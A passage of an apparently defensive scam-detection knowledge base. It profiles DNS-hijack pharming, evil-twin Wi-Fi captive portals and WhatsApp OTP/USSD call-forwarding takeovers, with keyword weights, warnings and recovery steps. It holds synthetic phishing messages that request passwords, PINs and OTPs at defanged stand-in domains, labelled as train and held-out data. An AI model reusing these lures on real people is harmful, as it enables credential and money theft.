      typical_targets: ['netbanking_users', 'home_router_owners', 'sme_finance_users'],
      typical_channels: ['fake_website', 'sms', 'email'],
      scammer_goal: 'Invisible traffic redirection to steal netbanking logins and OTPs',
      what_they_steal: ['netbanking_credentials', 'otps_and_session_cookies', 'bank_balances'],
      artifacts_requested: ['netbanking_user_id_password', 'otp', 'debit_card_pin']
    },
    tactic_tags: ['rogue_network_interception', 'brand_impersonation', 'credential_harvest', 'otp_request', 'session_hijack', 'urgency', 'link_click'],
    psychological_triggers: ['typed_url_confidence', 'security_alert_fear', 'maintenance_compliance'],
    keywords_hinglish: ['router dns hack bank site', 'sahi url type kiya fake page', 'netbanking maintenance otp maanga', 'certificate warning bank login', 'bina galti ke fake site khuli'],
    keywords_hi: ['डीएनएस हाइजैकिंग फार्मिंग स्कैम', 'वाईफाई राउटर से नकली बैंक साइट', 'सही पता लिखने पर भी फर्जी पेज', 'नेटबैंकिंग मेंटेनेंस के नाम पर ओटीपी', 'ब्राउज़र सर्टिफिकेट चेतावनी'],
    weighted_keywords: [
      { term: 'dns hijacking', lang: 'en', weight: 0.92 },
      { term: 'scheduled maintenance', lang: 'en', weight: 0.80 },
      { term: 're-enter your user id, password and otp', lang: 'en', weight: 0.92 },
      { term: 'sahi url type karke fake bank site', lang: 'hinglish', weight: 0.92 },
      { term: 'router dns change karke hack', lang: 'hinglish', weight: 0.94 },
      { term: 'राउटर डीएनएस बदलकर नकली बैंक पेज', lang: 'hi', weight: 0.94 },
      { term: 'मेंटेनेंस के नाम पर पासवर्ड और ओटीपी', lang: 'hi', weight: 0.90 }
    ],
    benign_lookalikes: [
      'Your bank’s genuine mobile app or official netbanking portal accessed over cellular data / trusted encrypted DNS (DoH) without unexpected card-PIN prompts or certificate errors.'
    ],
    hi_user_reports: [
      'मैंने अपने बैंक की वेबसाइट का पता बिल्कुल सही टाइप किया था, लेकिन पेज थोड़ा अलग दिखा और लॉगिन के बाद ओटीपी मांग लिया, जिसके बाद अनधिकृत लेनदेन हो गया।',
      'जांच करने पर पता चला कि हमारे घर के वाई-फाई राउटर की डीएनएस सेटिंग्स हैक करके ट्रैफिक नकली बैंक साइट पर मोड़ा गया था।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: '[Attacker hijacks home router DNS settings via default password or tampers local hosts file]', cues: ['rogue_network_interception'], intervention: 'Change your home Wi-Fi router’s default admin password and disable remote management.', risk: 'medium' },
      { phase: 'delivery_or_pivot', phrase: 'User types real bank address, but rogue DNS resolves to cloned server hxxps://bank-maint-mirror[.]example.', cues: ['brand_impersonation', 'lookalike_domain'], intervention: 'Watch for browser certificate warnings, layout differences, or password-manager autofill failures.', risk: 'high' },
      { phase: 'credential_capture', phrase: 'Welcome to Net Banking: Due to scheduled maintenance, enter User ID, Password, Card PIN & OTP.', cues: ['credential_harvest', 'otp_request'], intervention: 'Stop immediately if a familiar bank login suddenly asks for full card PIN, CVV, or maintenance OTP.', risk: 'critical' },
      { phase: 'exploitation', phrase: 'Attacker relays credentials and OTP in real time to log into the genuine bank session.', cues: ['session_hijack'], intervention: 'Switch to cellular data / mobile banking app and call your bank if an unexpected OTP arrives.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Funds transferred; attacker restores router DNS so the real site appears normal later.', cues: ['escalation_chain'], intervention: 'Reset router to factory settings, update firmware, configure trusted DNS, and call 1930.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 3, source_type: 'scammer_message', text: 'Welcome to Axis Net Banking Maintenance Portal at hxxps://axis-netmaint[.]example/login. Due to scheduled server migration, re-enter your Customer ID, Password, Debit Card PIN, and OTP to restore access within 10 minutes.', signals: ['brand_impersonation', 'credential_harvest', 'otp_request', 'deadline'], next: 'Attacker relays credentials and OTP to transfer funds on the real banking site.', interv: 'Close the page immediately; real banks never demand debit card PINs for site maintenance.' },
      { stage_no: 1, source_type: 'scammer_message', text: 'Your HDFC netbanking access will be blocked today due to incomplete KYC. Verify immediately at hxxps://hdfc-kyc-dns[.]example/verify to continue using online banking.', signals: ['brand_impersonation', 'lookalike_domain', 'urgency', 'link_click'], next: 'Cloned site captures login credentials and OTPs.', interv: 'Never open bank links from SMS; use your official mobile banking app.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'Security alert: An unusual login was detected on your netbanking account. Confirm your identity and OTP at hxxps://netbank-security-check[.]example/auth within 30 minutes or your profile will be frozen.', signals: ['fear_threat', 'credential_harvest', 'deadline', 'link_click'], next: 'Submitted login and OTP enable instant session hijack.', interv: 'Verify security alerts strictly inside your official banking app, not via links.' }
    ],
    extra_samples: [
      { stage_no: 2, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Browser Security Notice — Connection to bank portal redirected via network proxy hxxps://bank-secure-node[.]example/signin. Re-authenticate with your User ID and transaction password to proceed.', signals: ['rogue_network_interception', 'credential_harvest', 'brand_impersonation'], next: 'Traffic interception steals netbanking credentials.', interv: 'Disconnect from that Wi-Fi network, switch to mobile data, and audit router DNS settings.' },
      { stage_no: 0, lang: 'en', channel: 'fake_website', source_type: 'user_report', split: 'held_out_synthetic', text: 'I typed my bank URL correctly on my home Wi-Fi, entered my password and OTP on a slightly odd maintenance screen, and later discovered our router DNS had been hijacked.', signals: ['rogue_network_interception', 'credential_harvest', 'otp_request'], next: 'Attacker may remain on the router until reset.', interv: 'Factory-reset the router with a strong admin password, freeze bank accounts, and report to 1930.' },
      { stage_no: 3, lang: 'hinglish', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'NetBanking Server Maintenance: Apna User ID, Password aur ATM PIN ke saath OTP hxxps://bank-dns-verify[.]example/restore par daalein warna aapka online access 10 minute mein lock ho jayega.', signals: ['brand_impersonation', 'credential_harvest', 'otp_request', 'deadline'], next: 'Credentials aur OTP real-time mein use karke account se paise nikal liye jayenge.', interv: 'Agar bank login page achanak ATM PIN ya extra details maange toh turant band karein aur mobile data pe check karein.' },
      { stage_no: 1, lang: 'hinglish', channel: 'sms', source_type: 'scammer_message', split: 'dev', text: 'Alert: Aapka netbanking KYC pending hai aur aaj raat block ho jayega. Turant hxxps://sbi-net-restore[.]example/kyc par login karke OTP verify karein.', signals: ['brand_impersonation', 'link_click', 'deadline'], next: 'Nakli netbanking page pe password aur OTP chori ho jayega.', interv: 'SMS link se kabhi netbanking login mat karein; official app use karein.' },
      { stage_no: 3, lang: 'hi', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'नेटबैंकिंग सुरक्षा अपडेट: सिस्टम रखरखाव के कारण आगे बढ़ने के लिए अपनी यूजर आईडी, पासवर्ड, डेबिट कार्ड पिन और OTP लिंक hxxps://bank-update-gate[.]example/login पर दर्ज करें।', signals: ['brand_impersonation', 'credential_harvest', 'otp_request'], next: 'यह जानकारी सीधे ठगों के सर्वर पर जाकर खाते से पैसे निकालने में उपयोग होगी।', interv: 'यदि बैंक पेज अचानक कार्ड पिन या असामान्य जानकारी मांगे तो तुरंत बंद करें और राउटर जांचें।' },
      { stage_no: 2, lang: 'hi', channel: 'email', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'सुरक्षा चेतावनी: आपके बैंक खाते में संदिग्ध लॉगिन प्रयास हुआ है। 30 मिनट के भीतर लिंक hxxps://secure-bank-alert[.]example/auth पर अपनी पहचान सत्यापित करें, अन्यथा खाता फ्रीज हो जाएगा।', signals: ['fear_threat', 'link_click', 'deadline'], next: 'फर्जी लॉगिन पेज से नेटबैंकिंग पासवर्ड और ओटीपी चोरी हो जाएंगे।', interv: 'ईमेल या पॉपअप लिंक के बजाय सीधे अपने मोबाइल बैंकिंग ऐप से जांच करें।' },
      { stage_no: 0, lang: 'hi', channel: 'fake_website', source_type: 'user_report', split: 'train', text: 'घर के वाई-फाई पर मैंने बैंक की सही वेबसाइट लिखी थी, लेकिन नकली पेज खुल गया और ओटीपी डालने के बाद खाते से पैसे कट गए। बाद में राउटर का डीएनएस हैक मिला।', signals: ['rogue_network_interception', 'credential_harvest', 'otp_request'], next: 'राउटर रीसेट किए बिना अन्य डिवाइस भी जोखिम में रहते हैं।', interv: 'राउटर रीसेट कर नया पासवर्ड लगाएं, बैंक खाता फ्रीज कराएं और 1930 पर कॉल करें।' },
      { stage_no: 4, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Transaction Authorization Sync: Enter the 6-digit beneficiary addition OTP: 619204 sent to your registered mobile to finalize netbanking security upgrade.', signals: ['session_hijack', 'otp_request', 'brand_impersonation'], next: 'Attacker adds a mule beneficiary and drains funds on the genuine bank portal.', interv: 'Stop immediately when an OTP SMS mentions beneficiary addition or fund transfer.' },
      { stage_no: 5, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'NetBanking Maintenance Notice (Error 503): Portal temporarily unavailable. Clear your browser cache and retry login after 30 minutes.', signals: ['escalation_chain', 'rogue_network_interception'], next: 'Attacker restores normal DNS after draining funds so the real site loads later.', interv: 'Reset router DNS settings, freeze netbanking immediately, and report on 1930.' }
    ],
    warning: {
      en: 'This closely matches a Pharming / DNS Hijacking pattern. Snoopy highlights pattern risk rather than certainty, but compromised routers or DNS settings can redirect even correctly typed URLs to cloned banking pages. Switch to mobile data / official banking app and check your router DNS.',
      hinglish: 'Yeh situation Pharming / DNS Hijacking pattern se milta-julta lag raha hai. Hacked Wi-Fi router ki wajah se sahi bank URL type karne par bhi fake page khul sakta hai. Mobile data aur official banking app use karein aur router password badlein.',
      hi: 'यह स्थिति फार्मिंग और डीएनएस हाइजैकिंग के पैटर्न से मिलती-जुलती है। हैक किए गए राउटर से सही वेबसाइट पता लिखने पर भी नकली बैंक पेज खुल सकता है। कृपया मोबाइल डेटा और आधिकारिक बैंकिंग ऐप का उपयोग करें और राउटर सेटिंग्स जांचें।'
    },
    preventive_actions: [
      'Change default Wi-Fi router admin passwords, update firmware, and enable DNS-over-HTTPS (DoH) in browsers.',
      'Prefer official bank mobile apps over web browsers on untrusted networks.',
      'Abort login immediately if a familiar site shows certificate errors or asks for unusual card PINs.'
    ],
    recovery: [
      'Factory-reset your Wi-Fi router, set a strong admin password, and configure trusted DNS (e.g., 1.1.1.1 / 8.8.8.8 or ISP clean DNS).',
      'Call your bank to freeze netbanking/UPI and change passwords from mobile data.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and file at cybercrime.gov.in.',
      'Report compromised ISP routers or phishing domains to CERT-In.'
    ],
    extra_cross_refs: [
      { scam_id: 44, relation: 'shared_channel_mechanism' },
      { scam_id: 50, relation: 'shared_channel_mechanism' },
      { scam_id: 64, relation: 'shared_channel_mechanism' },
      { scam_id: 69, relation: 'escalation_neighbor' }
    ],
    likely_next: [32, 38, 69],
    extra_sources: []
  },

  37: {
    aliases: ['Fake Airport Free Wi-Fi Portal', 'Rogue Hotspot Credential Trap', 'Wi-Fi Pineapple Captive Portal Scam', 'ईविल-ट्विन वाई-फाई / नकली हॉटस्पॉट स्कैम'],
    category: 'malware_rogue_wifi',
    taxonomy: { domain: 'malware_remote', vector: 'web_phishing', fraud_type: 'evil_twin_rogue_hotspot_captive_portal', impersonated_entity_type: 'none' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'critical', urgency_pressure: 'low', target_vulnerability: ['air_travelers', 'cafe_workers', 'commuters'] },
    profile: {
      what_it_is: 'Attackers broadcast an open Wi-Fi hotspot at airports, cafes, hotels, or flights using the exact or near-identical SSID of the venue network. Victims who connect see a fake captive portal demanding their Google, social-media, or bank password and OTP to unlock free internet, enabling immediate account takeover and data theft.',
      summary: 'Rogue open Wi-Fi hotspots mimic airport or cafe SSIDs and display fake captive portals demanding Google, social, or bank passwords for internet access.',
      boundaries: {
        includes: ['Rogue Wi-Fi access points (Evil Twin / Wi-Fi Pineapple) impersonating public venue SSIDs', 'Captive portals asking for Gmail, Facebook, Instagram, or banking passwords/OTPs for Wi-Fi access'],
        excludes: ['Home router DNS tampering (#36)', 'Malicious public USB charging stations (#70)'],
        closest_confusable_scam_ids: [32, 36, 69, 70]
      },
      how_it_unfolds: 'Using a portable hotspot with a strong open signal named e.g. Airport_Free_WiFi, the attacker lures travelers’ phones into connecting manually or automatically. A spoofed captive portal prompts for Google/Microsoft or social-media login plus OTP, stealing credentials and hijacking cloud photos, email, and banking.',
      updated_variants: ['In-flight and airport terminal Evil-Twin Wi-Fi attacks', 'Auto-connect spoofing of previously saved public SSIDs', 'Captive portals pushing fake Wi-Fi helper apps or VPN profiles'],
      how_it_was_exposed: 'Reported by BleepingComputer (7-year prison sentence for in-flight Evil-Twin Wi-Fi attacker stealing credentials/photos), NBC Bay Area, Kaspersky, and Okta identity advisories.',
      actor_profile: 'On-site rogue access-point operators targeting busy transit hubs and cafes.',
      typical_targets: ['airport_passengers', 'cafe_and_hotel_guests', 'remote_workers'],
      typical_channels: ['fake_website', 'browser_popup', 'other'],
      scammer_goal: 'Wi-Fi traffic interception and captive-portal credential theft',
      what_they_steal: ['google_and_social_passwords', 'private_cloud_photos', 'otps_and_banking_sessions'],
      artifacts_requested: ['google_or_social_login', 'otp_on_captive_portal', 'wifi_profile_install']
    },
    tactic_tags: ['rogue_network_interception', 'brand_impersonation', 'credential_harvest', 'otp_request', 'link_click', 'session_hijack'],
    psychological_triggers: ['convenience_free_wifi', 'venue_trust', 'habitual_captive_login'],
    keywords_hinglish: ['free airport wifi google login', 'captive portal password maanga', 'duplicate wifi hotspot', 'cafe wifi se account hack', 'open network bina password'],
    keywords_hi: ['नकली एयरपोर्ट फ्री वाई-फाई', 'ईविल ट्विन हॉटस्पॉट स्कैम', 'कैप्टिव पोर्टल पर गूगल पासवर्ड', 'सार्वजनिक वाई-फाई से खाता हैक', 'बिना पासवर्ड का मजबूत सिग्नल'],
    weighted_keywords: [
      { term: 'captive portal', lang: 'en', weight: 0.88 },
      { term: 'sign in with your google account to get internet', lang: 'en', weight: 0.92 },
      { term: 'airport free wi-fi', lang: 'en', weight: 0.85 },
      { term: 'free wifi ke liye google password daala', lang: 'hinglish', weight: 0.92 },
      { term: 'airport wifi captive portal login', lang: 'hinglish', weight: 0.90 },
      { term: 'फ्री वाई-फाई के लिए गूगल पासवर्ड मांगा', lang: 'hi', weight: 0.94 },
      { term: 'नकली वाई-फाई हॉटस्पॉट पोर्टल', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'Official airport or hotel Wi-Fi verified with the venue counter that only uses a printed voucher code or one-time SMS boarding verification without asking for your Gmail, social, or bank password.'
    ],
    hi_user_reports: [
      'मैं एयरपोर्ट पर बिल्कुल आधिकारिक नाम वाले फ्री वाई-फाई से जुड़ा और इंटरनेट चलाने के लिए उसने मुझसे गूगल अकाउंट का पासवर्ड और ओटीपी मांग लिया।',
      'लॉगिन करने के बाद मेरा सोशल मीडिया और ईमेल खाता हैक हो गया और मेरी निजी तस्वीरें चोरी हो गईं।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Strong open Wi-Fi broadcast: "Airport_Free_WiFi_5G" (No password, full signal).', cues: ['rogue_network_interception', 'brand_impersonation'], intervention: 'Confirm the exact official SSID with venue staff and disable auto-connect to open Wi-Fi.', risk: 'medium' },
      { phase: 'delivery_or_pivot', phrase: 'Network Sign-In Required: Tap to authenticate on our captive portal.', cues: ['link_click'], intervention: 'Be cautious whenever an unfamiliar open hotspot pops up a sign-in page.', risk: 'medium' },
      { phase: 'credential_capture', phrase: 'Welcome to Free Wi-Fi! Sign in with your Google/Instagram/Bank password and OTP to unlock internet.', cues: ['credential_harvest', 'otp_request'], intervention: 'NEVER enter your Gmail, social-media, or bank password on a Wi-Fi captive portal.', risk: 'critical' },
      { phase: 'exploitation', phrase: 'Attacker captures plaintext credentials/cookies and intercepts unencrypted traffic.', cues: ['session_hijack'], intervention: 'Disconnect from the Wi-Fi immediately and switch to cellular data.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Victim’s cloud photos, email, and social accounts accessed remotely after travel.', cues: ['escalation_chain'], intervention: 'Rotate compromised passwords from cellular data, revoke sessions, and report on cybercrime.gov.in.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 3, source_type: 'scammer_message', text: 'Welcome to Terminal-3 Free Wi-Fi at hxxps://airport-wifi-portal[.]example/auth. Sign in with your Google account and password to accept terms and activate complimentary high-speed internet.', signals: ['rogue_network_interception', 'brand_impersonation', 'credential_harvest'], next: 'Submitted Google email and password immediately grant attacker full account access.', interv: 'Disconnect immediately; real airport Wi-Fi never requires your personal Gmail password.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'Wi-Fi Login Required — Network: Airport_Free_WiFi_5G (Open). Tap hxxps://guest-hotspot-login[.]example/social and sign in with your Instagram or Facebook credentials to start your free 2-hour session.', signals: ['rogue_network_interception', 'credential_harvest', 'link_click'], next: 'Social credentials are stolen to hijack accounts or extort private photos.', interv: 'Confirm the official network name at the airport helpdesk or use your cellular hotspot.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'Your Wi-Fi session has expired. Re-enter your netbanking or email credentials and OTP at hxxps://secure-hotspot-reauth[.]example/login to reconnect—this connection is encrypted.', signals: ['rogue_network_interception', 'credential_harvest', 'otp_request'], next: 'Credentials and OTP are harvested over the rogue access point.', interv: 'Disconnect from the Wi-Fi immediately and switch to mobile data.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Cafe Bean Guest Wi-Fi: Install our Wi-Fi security profile from hxxps://cafebean-wifi[.]example/profile and confirm your email password to enjoy unlimited browsing.', signals: ['rogue_network_interception', 'malware_delivery', 'credential_harvest'], next: 'Profile or credentials let attacker intercept traffic and hijack email.', interv: 'Never install configuration profiles or enter email passwords for cafe Wi-Fi.' },
      { stage_no: 0, lang: 'en', channel: 'fake_website', source_type: 'user_report', split: 'held_out_synthetic', text: 'At the airport I joined an open Wi-Fi network matching the terminal name, entered my Google password and OTP on its sign-in page, and later my cloud photos and email were accessed.', signals: ['rogue_network_interception', 'credential_harvest', 'otp_request'], next: 'Stolen Google/social session enables extortion or contact phishing.', interv: 'Change Google and social passwords immediately on mobile data and revoke unknown devices.' },
      { stage_no: 3, lang: 'hinglish', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Airport Free Wi-Fi chalane ke liye hxxps://free-wifi-login[.]example/google par apna Gmail ID, password aur OTP daalein, 24 ghante ka free internet turant shuru hoga.', signals: ['rogue_network_interception', 'credential_harvest', 'otp_request'], next: 'Password aur OTP daalte hi Gmail aur social accounts hack ho jayenge.', interv: 'Free Wi-Fi ke liye kabhi apna Gmail ya Instagram password mat daalein; mobile data use karein.' },
      { stage_no: 2, lang: 'hinglish', channel: 'browser_popup', source_type: 'scammer_message', split: 'dev', text: 'Hotel Guest Wi-Fi Error: Session reconnect karne ke liye apna Facebook ya Google account login dobara verify karein, bina verification internet band rahega.', signals: ['rogue_network_interception', 'credential_harvest'], next: 'Captive portal ke zariye personal account credentials chori honge.', interv: 'Hotel reception se official Wi-Fi password poochhein, open network par login mat karein.' },
      { stage_no: 3, lang: 'hi', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'एयरपोर्ट फ्री वाई-फाई में आपका स्वागत है। मुफ्त इंटरनेट शुरू करने के लिए लिंक hxxps://airport-free-net[.]example/login पर अपने गूगल खाते का पासवर्ड और OTP दर्ज करें।', signals: ['rogue_network_interception', 'credential_harvest', 'otp_request'], next: 'पासवर्ड और ओटीपी डालते ही आपका गूगल और सोशल मीडिया खाता हैक हो जाएगा।', interv: 'फ्री वाई-फाई चलाने के लिए कभी अपना ईमेल या सोशल मीडिया पासवर्ड दर्ज न करें।' },
      { stage_no: 2, lang: 'hi', channel: 'browser_popup', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'नेटवर्क प्रमाणीकरण आवश्यक: इस कैफे वाई-फाई पर जारी रखने के लिए अपनी ईमेल आईडी और बैंक/सोशल लॉगिन विवरण सत्यापित करें।', signals: ['rogue_network_interception', 'credential_harvest'], next: 'नकली हॉटस्पॉट सारा डेटा और लॉगिन पासवर्ड रिकॉर्ड कर लेगा।', interv: 'तुरंत वाई-फाई बंद करें और सुरक्षित मोबाइल डेटा का उपयोग करें।' },
      { stage_no: 0, lang: 'hi', channel: 'fake_website', source_type: 'user_report', split: 'train', text: 'एयरपोर्ट पर आधिकारिक नाम वाले फ्री वाई-फाई से जुड़ने पर उसने गूगल पासवर्ड और ओटीपी मांगा। कुछ घंटों बाद मेरा सोशल मीडिया खाता हैक हो गया।', signals: ['rogue_network_interception', 'credential_harvest', 'session_hijack'], next: 'हैक किए गए खाते से संपर्कों को ठगा जा सकता है।', interv: 'तुरंत वाई-फाई भूल जाएं (Forget Network), सभी पासवर्ड बदलें और cybercrime.gov.in पर रिपोर्ट करें।' },
      { stage_no: 4, lang: 'en', channel: 'browser_popup', source_type: 'scammer_message', split: 'train', text: 'Hotspot Verification Step 2: Enter the 6-digit Google SMS OTP: 739102 you just received to confirm device ownership and unlock 5G airport speed.', signals: ['rogue_network_interception', 'otp_request', 'session_hijack'], next: 'Attacker completes Google/cloud login and downloads private backups.', interv: 'Disconnect immediately and never enter an account OTP on a Wi-Fi portal.' },
      { stage_no: 5, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Free Wi-Fi Connected! Your session is now active; if your email or social app asks to re-login today, ignore routine security alerts.', signals: ['rogue_network_interception', 'escalation_chain'], next: 'Stolen credentials are used later to access email, cloud photos, and banking.', interv: 'Forget the Wi-Fi network, switch to mobile data, and reset all credentials immediately.' }
    ],
    warning: {
      en: 'This closely matches an Evil-Twin Wi-Fi / Rogue Hotspot pattern. Snoopy highlights pattern risk rather than certainty, but real airport, hotel, or cafe Wi-Fi portals never ask for your Gmail, social-media, or banking passwords. Disconnect and switch to cellular data.',
      hinglish: 'Yeh situation Evil-Twin Free Wi-Fi pattern se milta-julta lag raha hai. Asli airport ya cafe Wi-Fi chalane ke liye kabhi Gmail, Facebook ya bank password nahi maangta. Turant Wi-Fi disconnect karke mobile data use karein.',
      hi: 'यह स्थिति ईविल-ट्विन वाई-फाई / नकली हॉटस्पॉट घोटाले जैसी प्रतीत होती है। कोई भी असली एयरपोर्ट या कैफे वाई-फाई इंटरनेट देने के लिए आपका जीमेल, सोशल मीडिया या बैंक पासवर्ड नहीं मांगता। तुरंत वाई-फाई बंद कर मोबाइल डेटा उपयोग करें।'
    },
    preventive_actions: [
      'Disable "Auto-Join" / auto-connect for open public Wi-Fi networks on phones and laptops.',
      'Never enter Gmail, social-media, or bank passwords into a Wi-Fi captive portal.',
      'Use cellular data or a trusted VPN when traveling through airports, hotels, and cafes.'
    ],
    recovery: [
      'Forget the rogue Wi-Fi network immediately and switch to cellular data.',
      'Reset any passwords entered on the portal, revoke active sessions, and check account recovery emails/phones.'
    ],
    reporting: [
      'Report the rogue network to airport/hotel security and file at cybercrime.gov.in (or 1930 if financial loss occurred).'
    ],
    extra_cross_refs: [
      { scam_id: 41, relation: 'escalation_neighbor' },
      { scam_id: 59, relation: 'escalation_neighbor' },
      { scam_id: 69, relation: 'shared_channel_mechanism' }
    ],
    likely_next: [32, 38, 69],
    extra_sources: []
  },

  38: {
    aliases: ['WhatsApp 6-Digit OTP Hijack', 'USSD Call-Forwarding WhatsApp Scam', 'Hijacked Contact Emergency Money Scam', 'व्हाट्सएप अकाउंट हैक / टेकओवर स्कैम'],
    category: 'impersonation_account_takeover',
    taxonomy: { domain: 'impersonation', vector: 'voice_call', fraud_type: 'whatsapp_otp_and_ussd_account_hijack', impersonated_entity_type: 'telecom' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'critical', urgency_pressure: 'high', target_vulnerability: ['all_whatsapp_users', 'elderly', 'friends_and_relatives_of_victims'] },
    profile: {
      what_it_is: 'Fraudsters pose as WhatsApp support, a courier, or a friend and trick victims into reading out the 6-digit WhatsApp registration OTP (or dialing a `*401*` / `**21*` call-forwarding USSD code to route OTP calls). Once registered on the attacker’s phone, they lock out the victim and message contacts asking for urgent Rs. 5,000–25,000 transfers.',
      summary: 'Attackers trick users into sharing their 6-digit WhatsApp verification code or dialing USSD forwarding codes, then hijack the account to scam contacts.',
      boundaries: {
        includes: ['Fake support/friend calls asking for the 6-digit WhatsApp registration code', 'USSD call-forwarding tricks (`*401*`/`**21*`) capturing voice OTPs', 'Hijacked WhatsApp accounts messaging friends/relatives for urgent airport/hospital transfers'],
        excludes: ['Newly created duplicate Instagram/Facebook profiles without hijacking the real account (#39)', 'SIM-swap carrier port fraud (#71)'],
        closest_confusable_scam_ids: [39, 41, 59, 71]
      },
      how_it_unfolds: 'Attacker triggers a WhatsApp login for the victim’s number and calls pretending to be WhatsApp Support warning of account deletion—or tricks them into dialing a call-forwarding code to "receive money". Reading the 6-digit code hands over the account; the attacker enables 2FA PIN, locks the victim out, and blasts urgent money requests to contacts.',
      updated_variants: ['Call-forwarding USSD codes (`*401*` / `**21*`) disguised as prize/delivery verification', 'Hijacked WhatsApp accounts targeting senior officials’ staff and relatives', 'Enabling attacker Two-Step Verification PIN to delay victim recovery'],
      how_it_was_exposed: 'Reported in Times of India (Pune WhatsApp verification code scam ₹5k-10k contact fraud; Chandigarh Ex-DGP WhatsApp hack via dialed code), I4C DOs & DON’Ts, and Safer Internet India.',
      actor_profile: 'Account-takeover fraudsters monetizing hijacked social trust graphs.',
      typical_targets: ['whatsapp_users_without_2fa', 'friends_and_relatives_in_contacts'],
      typical_channels: ['phone_call', 'whatsapp', 'sms'],
      scammer_goal: 'WhatsApp account takeover and rapid friend-network money extraction',
      what_they_steal: ['whatsapp_account_control', 'contact_money_transfers', 'chat_history_and_media'],
      artifacts_requested: ['six_digit_whatsapp_code', 'ussd_dial_code', 'urgent_friend_upi_transfer']
    },
    tactic_tags: ['otp_request', 'brand_impersonation', 'trust_of_known_person', 'urgency', 'deadline', 'payment_request', 'escalation_chain', 'authority_impersonation'],
    psychological_triggers: ['fear_of_account_loss', 'friend_loyalty_urgency', 'authority_trust'],
    keywords_hinglish: ['whatsapp 6 digit code batao', 'whatsapp deactivate ho jayega', 'account hack dost paise maang raha', 'airport pe phas gaya hoon', 'call mat karo message karo'],
    keywords_hi: ['व्हाट्सएप वेरिफिकेशन कोड ओटीपी', 'व्हाट्सएप अकाउंट बंद होने की धमकी', 'हैक अकाउंट से दोस्तों से पैसे मांगना', 'फोन खराब है कॉल मत करना', 'व्हाट्सएप लॉगआउट और हैक होना'],
    weighted_keywords: [
      { term: 'six-digit code', lang: 'en', weight: 0.92 },
      { term: 'whatsapp support', lang: 'en', weight: 0.86 },
      { term: 'stuck at the airport', lang: 'en', weight: 0.85 },
      { term: 'whatsapp 6 digit otp batao', lang: 'hinglish', weight: 0.95 },
      { term: 'airport pe stuck hoon paise bhejo call mat karna', lang: 'hinglish', weight: 0.92 },
      { term: 'व्हाट्सएप का छह अंकों का कोड बताएं', lang: 'hi', weight: 0.95 },
      { term: 'मेरा अकाउंट हैक हो गया दोस्तों से पैसे मांगे', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'Genuine WhatsApp SMS alerts stating your verification code without anyone calling to ask for it, or a real friend calling you on voice/video before asking for urgent help.'
    ],
    hi_user_reports: [
      'मुझे कॉल आया कि मेरा व्हाट्सएप बंद होने वाला है और चालू रखने के लिए 6 अंकों का कोड बताना होगा। कोड बताते ही मेरा व्हाट्सएप लॉगआउट हो गया।',
      'इसके बाद हैकर ने मेरे व्हाट्सएप से मेरे सभी कॉन्टैक्ट्स को इमरजेंसी बताकर पैसे मांगे और मेरे चाचा ने Rs. 20,000 भेज भी दिए।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Hi, this is WhatsApp Support—your account is flagged for deletion today unless verified.', cues: ['brand_impersonation', 'deadline'], intervention: 'WhatsApp never calls users to warn of account deletion or ask for codes.', risk: 'medium' },
      { phase: 'credential_capture', phrase: 'Read out the 6-digit verification code on your SMS (or dial *401*98xxxxxx12) to verify.', cues: ['otp_request', 'urgency'], intervention: 'Never share a 6-digit WhatsApp code or dial `*401*` / `**21*` forwarding codes.', risk: 'critical' },
      { phase: 'account_takeover', phrase: '[Attacker registers victim’s number on new phone and sets a Two-Step Verification PIN]', cues: ['session_hijack'], intervention: 'Always enable your own Two-Step Verification PIN inside WhatsApp Settings -> Account.', risk: 'critical' },
      { phase: 'exploitation', phrase: 'Hi, stuck at airport / hospital—send Rs. 15,000 urgently to 98xxxxxx12, don’t call, phone mic broken!', cues: ['trust_of_known_person', 'payment_request', 'secrecy'], intervention: 'Always verify via a normal phone call before sending money to a messaging friend.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Victim locked out for hours while contacts lose money; attacker moves to next contact list.', cues: ['escalation_chain'], intervention: 'Warn contacts immediately via SMS/call/social status, re-register WhatsApp, and dial ##002# to cancel forwarding.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 2, source_type: 'scammer_call_script', text: 'Hello, I am calling from WhatsApp Support Desk. Your account will be deleted today due to suspicious activity. You just received a six-digit verification code—read that OTP to me now to keep your account active.', signals: ['brand_impersonation', 'otp_request', 'deadline'], next: 'Attacker registers the victim’s WhatsApp on their device and locks the victim out.', interv: 'Hang up immediately; WhatsApp support never calls asking for verification codes.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Hi, I am stuck at the airport and my wallet was stolen. Can you send Rs. 15,000 urgently to 98xxxxxx12? I will return it tomorrow morning. Please do not call, my speaker is broken.', signals: ['trust_of_known_person', 'payment_request', 'urgency', 'secrecy'], next: 'Friends and relatives transfer money believing the real contact is in trouble.', interv: 'Always call the friend directly on their normal cellular number before sending money.' },
